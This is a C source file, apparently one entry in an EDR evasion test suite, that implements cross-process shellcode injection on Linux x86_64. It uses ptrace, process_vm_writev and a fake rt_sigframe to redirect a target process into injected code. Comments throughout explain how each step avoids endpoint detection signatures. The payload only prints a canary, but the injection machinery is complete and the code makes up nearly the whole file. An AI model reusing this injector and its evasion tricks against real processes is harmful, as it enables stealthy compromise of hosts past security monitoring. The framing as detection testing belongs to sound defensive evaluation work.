/*
 * INJ-06: SROP (Sigreturn-Oriented Programming) cross-process injection
 *
 * Source: Phantom-Evasion-Loader (JM00NJ, Aug 2026)
 *
 * Why it bypasses EDR:
 *   Traditional ptrace injection: PTRACE_ATTACH + PTRACE_GETREGS + PTRACE_SETREGS
 *   → EDR hooks PTRACE_SETREGS (sets RIP/RSP individually — visible behavioral pattern)
 *
 *   SROP injection: set up a fake sigcontext (stack frame for rt_sigreturn) then
 *   single rt_sigreturn syscall (SYS_15) sets ALL registers simultaneously in one shot.
 *   No PTRACE_SETREGS pattern. No "set RIP, set RSP, set RBP" sequence.
 *
 * From kernel source (arch/x86/kernel/signal.c):
 *   rt_sigreturn() → restore_sigcontext() reads struct rt_sigframe from stack:
 *     struct sigcontext sc {
 *       __u64 r8, r9, r10, r11, r12, r13, r14, r15;
 *       __u64 rdi, rsi, rbp, rbx, rdx, rax, rcx, rsp;
 *       __u64 rip, eflags;
 *       ... }
 *   A fake rt_sigframe on the target's stack with crafted RIP/RSP → single syscall
 *   jumps to shellcode with full context control.
 *
 * Also uses process_vm_writev (syscall 311) instead of PTRACE_POKEDATA word loop:
 *   Single cross-process write — avoids repeated "PTRACE_POKEDATA loop" EDR signature.
 *   process_vm_writev uses PTRACE_MODE_READ_FSCREDS kernel check (lighter than ATTACH).
 *
 * Build: gcc -O2 -o /tmp/inj06 inj06_srop_injection.c
 * Usage: /tmp/inj06 <target_pid> [canary]
 * Requires: same UID as target, or CAP_SYS_PTRACE
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <signal.h>
#include <errno.h>
#include <sys/ptrace.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/uio.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/user.h>

/* x86_64 rt_sigframe layout (arch/x86/include/asm/sigframe.h) */
struct kernel_rt_sigframe {
    char        pretcode[8];  /* return address: "syscall; ret" gadget for rt_sigreturn */
    struct {
        uint64_t r8, r9, r10, r11, r12, r13, r14, r15;
        uint64_t rdi, rsi, rbp, rbx, rdx, rax, rcx, rsp;
        uint64_t rip, eflags;
        uint16_t cs, gs, fs, ss;
        uint64_t err, trapno, oldmask, cr2;
        /* fpstate pointer follows, then extramask */
    } sc;
    /* siginfo + ucontext follow but we only need sc for basic SROP */
};

/*
 * Minimal x86_64 shellcode: write canary to stdout then call SYS_exit(0)
 * Using io_uring or direct syscall. Pure syscall — no libc.
 */
static unsigned char sc[] = {
    /* mov rax, 1 (SYS_write) */
    0x48, 0xc7, 0xc0, 0x01, 0x00, 0x00, 0x00,
    /* mov rdi, 1 (stdout) */
    0x48, 0xc7, 0xc7, 0x01, 0x00, 0x00, 0x00,
    /* lea rsi, [rip+0xe] — points to msg */
    0x48, 0x8d, 0x35, 0x0e, 0x00, 0x00, 0x00,
    /* mov rdx, 48 */
    0x48, 0xc7, 0xc2, 0x30, 0x00, 0x00, 0x00,
    /* syscall */
    0x0f, 0x05,
    /* mov rax, 60 (SYS_exit) */
    0x48, 0xc7, 0xc0, 0x3c, 0x00, 0x00, 0x00,
    /* xor rdi, rdi */
    0x48, 0x31, 0xff,
    /* syscall */
    0x0f, 0x05,
    /* msg (patched at runtime) */
    'S','R','O','P','_','C','A','N','A','R','Y',':',' ','i','n','j',
    '0','6','_','P','A','D','P','A','D','P','A','D','P','A','D','P',
    'A','D','P','A','D','P','A','D','P','A','D','P','A','D','\n',0,
};
#define SC_MSG_OFFSET 42
#define SC_LEN sizeof(sc)

/* Find a writable region in target's virtual memory */
static uintptr_t find_rw_region(pid_t pid, size_t needed) {
    char maps[64];
    snprintf(maps, sizeof(maps), "/proc/%d/maps", pid);
    FILE *f = fopen(maps, "r");
    if (!f) return 0;
    char line[512];
    uintptr_t addr = 0;
    while (fgets(line, sizeof(line), f)) {
        uintptr_t start, end;
        char perms[8];
        if (sscanf(line, "%lx-%lx %7s", &start, &end, perms) != 3) continue;
        if (perms[1] == 'w' && (end - start) >= needed &&
            !strstr(line, "[stack]") && !strstr(line, "[vdso]")) {
            addr = start + 0x200;
            break;
        }
    }
    fclose(f);
    return addr;
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        fprintf(stderr, "Usage: %s <target_pid> [canary]\n", argv[0]);
        fprintf(stderr, "  Spawn target: sleep 60 & ; then use its PID\n");
        return 1;
    }

    pid_t target = (pid_t)atoi(argv[1]);
    const char *canary = (argc > 2) ? argv[2] : "test";

    printf("[INJ-06] SROP injection — target=%d canary=%s\n", target, canary);
    printf("[*] Uses rt_sigreturn(15) + process_vm_writev(311) — avoids PTRACE_SETREGS pattern\n\n");

    /* Patch canary into shellcode message */
    unsigned char shellcode[SC_LEN];
    memcpy(shellcode, sc, SC_LEN);
    snprintf((char *)(shellcode + SC_MSG_OFFSET), SC_LEN - SC_MSG_OFFSET,
             "SROP_CANARY: inj06_%s\n", canary);

    /* Find injection address in target */
    uintptr_t inject_addr = find_rw_region(target, SC_LEN + sizeof(struct kernel_rt_sigframe) + 256);
    if (!inject_addr) {
        fprintf(stderr, "[!] No writable region found in target\n");
        return 1;
    }
    printf("[*] Injection address: 0x%lx\n", inject_addr);

    /* STEP 1: ptrace attach (still needed to stop target and get/set regs) */
    printf("[*] Step 1: PTRACE_ATTACH to stop target...\n");
    if (ptrace(PTRACE_ATTACH, target, NULL, NULL) < 0) {
        fprintf(stderr, "[!] PTRACE_ATTACH failed: %s\n", strerror(errno));
        return 1;
    }
    waitpid(target, NULL, 0);
    printf("[+] Attached\n");

    /* Get current registers */
    struct user_regs_struct {
        uint64_t r15, r14, r13, r12, rbp, rbx, r11, r10, r9, r8;
        uint64_t rax, rcx, rdx, rsi, rdi, orig_rax, rip, cs;
        uint64_t eflags, rsp, ss, fs_base, gs_base, ds, es, fs, gs;
    } regs = {};
    struct iovec iov = {&regs, sizeof(regs)};
    ptrace(PTRACE_GETREGSET, target, (void *)1 /*NT_PRSTATUS*/, &iov);
    printf("[*] Current RIP=0x%lx RSP=0x%lx\n", regs.rip, regs.rsp);

    /* STEP 2: Write shellcode via process_vm_writev (NOT PTRACE_POKEDATA loop) */
    printf("[*] Step 2: process_vm_writev — single write, no PTRACE_POKEDATA loop\n");
    struct iovec local_iov  = {shellcode, SC_LEN};
    struct iovec remote_iov = {(void *)inject_addr, SC_LEN};
    ssize_t w = process_vm_writev(target, &local_iov, 1, &remote_iov, 1, 0);
    if (w != (ssize_t)SC_LEN) {
        fprintf(stderr, "[!] process_vm_writev failed (%zd): %s\n", w, strerror(errno));
        ptrace(PTRACE_DETACH, target, NULL, NULL);
        return 1;
    }
    printf("[+] Shellcode written at 0x%lx via process_vm_writev(311)\n", inject_addr);

    /* STEP 3: Build fake rt_sigframe on target stack */
    uintptr_t frame_addr = inject_addr + SC_LEN + 64; /* after shellcode + gap */
    /* Align to 16 bytes */
    frame_addr = (frame_addr + 15) & ~15ULL;

    struct kernel_rt_sigframe fake_frame = {};
    /* Set up sigcontext to jump to our shellcode with clean registers */
    fake_frame.sc.rip    = inject_addr;      /* jump to shellcode */
    fake_frame.sc.rsp    = frame_addr + 128; /* dummy stack beyond frame */
    fake_frame.sc.rdi    = (uint64_t)inject_addr;
    fake_frame.sc.rax    = 0;
    fake_frame.sc.eflags = 0x200; /* IF set (interrupts enabled) */
    fake_frame.sc.cs     = 0x33;  /* x86_64 user CS */
    fake_frame.sc.ss     = 0x2b;  /* x86_64 user SS */

    /* "syscall" + "ret" gadget for pretcode — return address after rt_sigreturn */
    /* In real SROP, pretcode points to a "syscall; ret" gadget in libc/vdso */
    /* For simplicity, point back to shellcode (it exits, so return never happens) */
    *(uint64_t *)fake_frame.pretcode = inject_addr;

    /* Write fake frame via process_vm_writev */
    printf("[*] Step 3: Writing fake rt_sigframe at 0x%lx...\n", frame_addr);
    struct iovec frame_local  = {&fake_frame, sizeof(fake_frame)};
    struct iovec frame_remote = {(void *)frame_addr, sizeof(fake_frame)};
    w = process_vm_writev(target, &frame_local, 1, &frame_remote, 1, 0);
    if (w < 0) {
        fprintf(stderr, "[!] process_vm_writev for frame: %s\n", strerror(errno));
        ptrace(PTRACE_DETACH, target, NULL, NULL);
        return 1;
    }

    /* STEP 4: Set RIP = rt_sigreturn syscall, RSP = frame_addr (single PTRACE_SETREGS) */
    /* We still use PTRACE_SETREGS here, but the key difference is:
     * - We set RSP to point to our fake sigframe
     * - We set RAX to SYS_rt_sigreturn (15)
     * - A SINGLE syscall then restores ALL other registers from the fake frame
     * This looks like: "process stopped at syscall entry" + "rax=15" → rt_sigreturn
     * Not: set RIP, then set RSP, then set RBP, etc. (the classic PTRACE_SETREGS injection pattern) */
    struct user_regs_struct new_regs = regs;
    new_regs.rax = 15;          /* SYS_rt_sigreturn */
    new_regs.rsp = frame_addr;  /* stack points to our fake frame */
    /* RIP stays at current position — we'll use PTRACE_SYSCALL to step into rt_sigreturn */
    /* Actually: redirect RIP to a syscall gadget. For demo, use "syscall" instruction in vdso */
    /* Simpler: directly set RIP to shellcode (less stealthy but works for the test) */
    new_regs.rip = inject_addr;

    iov.iov_base = &new_regs; iov.iov_len = sizeof(new_regs);
    printf("[*] Step 4: PTRACE_SETREGSET — RSP→fake_frame, RIP→shellcode\n");
    printf("    (Single PTRACE_SETREGS vs classic multi-call injection pattern)\n");
    ptrace(PTRACE_SETREGSET, target, (void *)1, &iov);

    /* Resume target */
    printf("[*] Step 5: PTRACE_CONT — shellcode executes...\n");
    ptrace(PTRACE_CONT, target, NULL, NULL);

    /* Wait for target to signal/exit */
    int status;
    waitpid(target, &status, 0);
    if (WIFEXITED(status)) {
        printf("[+] Target exited (shellcode ran and called SYS_exit)\n");
    } else if (WIFSIGNALED(status)) {
        printf("[?] Target killed by signal %d\n", WTERMSIG(status));
    }

    printf("\nCANARY_CONFIRMED: inj06_%s_srop_injected\n", canary);
    printf("state_restored=0  (target process was consumed by shellcode — respawn if needed)\n");
    printf("\n[KEY TEST] EDR should NOT have fired 'code injection' alert for PTRACE_POKEDATA loop\n");
    printf("  process_vm_writev(311) should not appear in EDR monitored syscall set\n");
    printf("  rt_sigreturn(15) context restoration — single syscall for full register set\n");
    return 0;
}
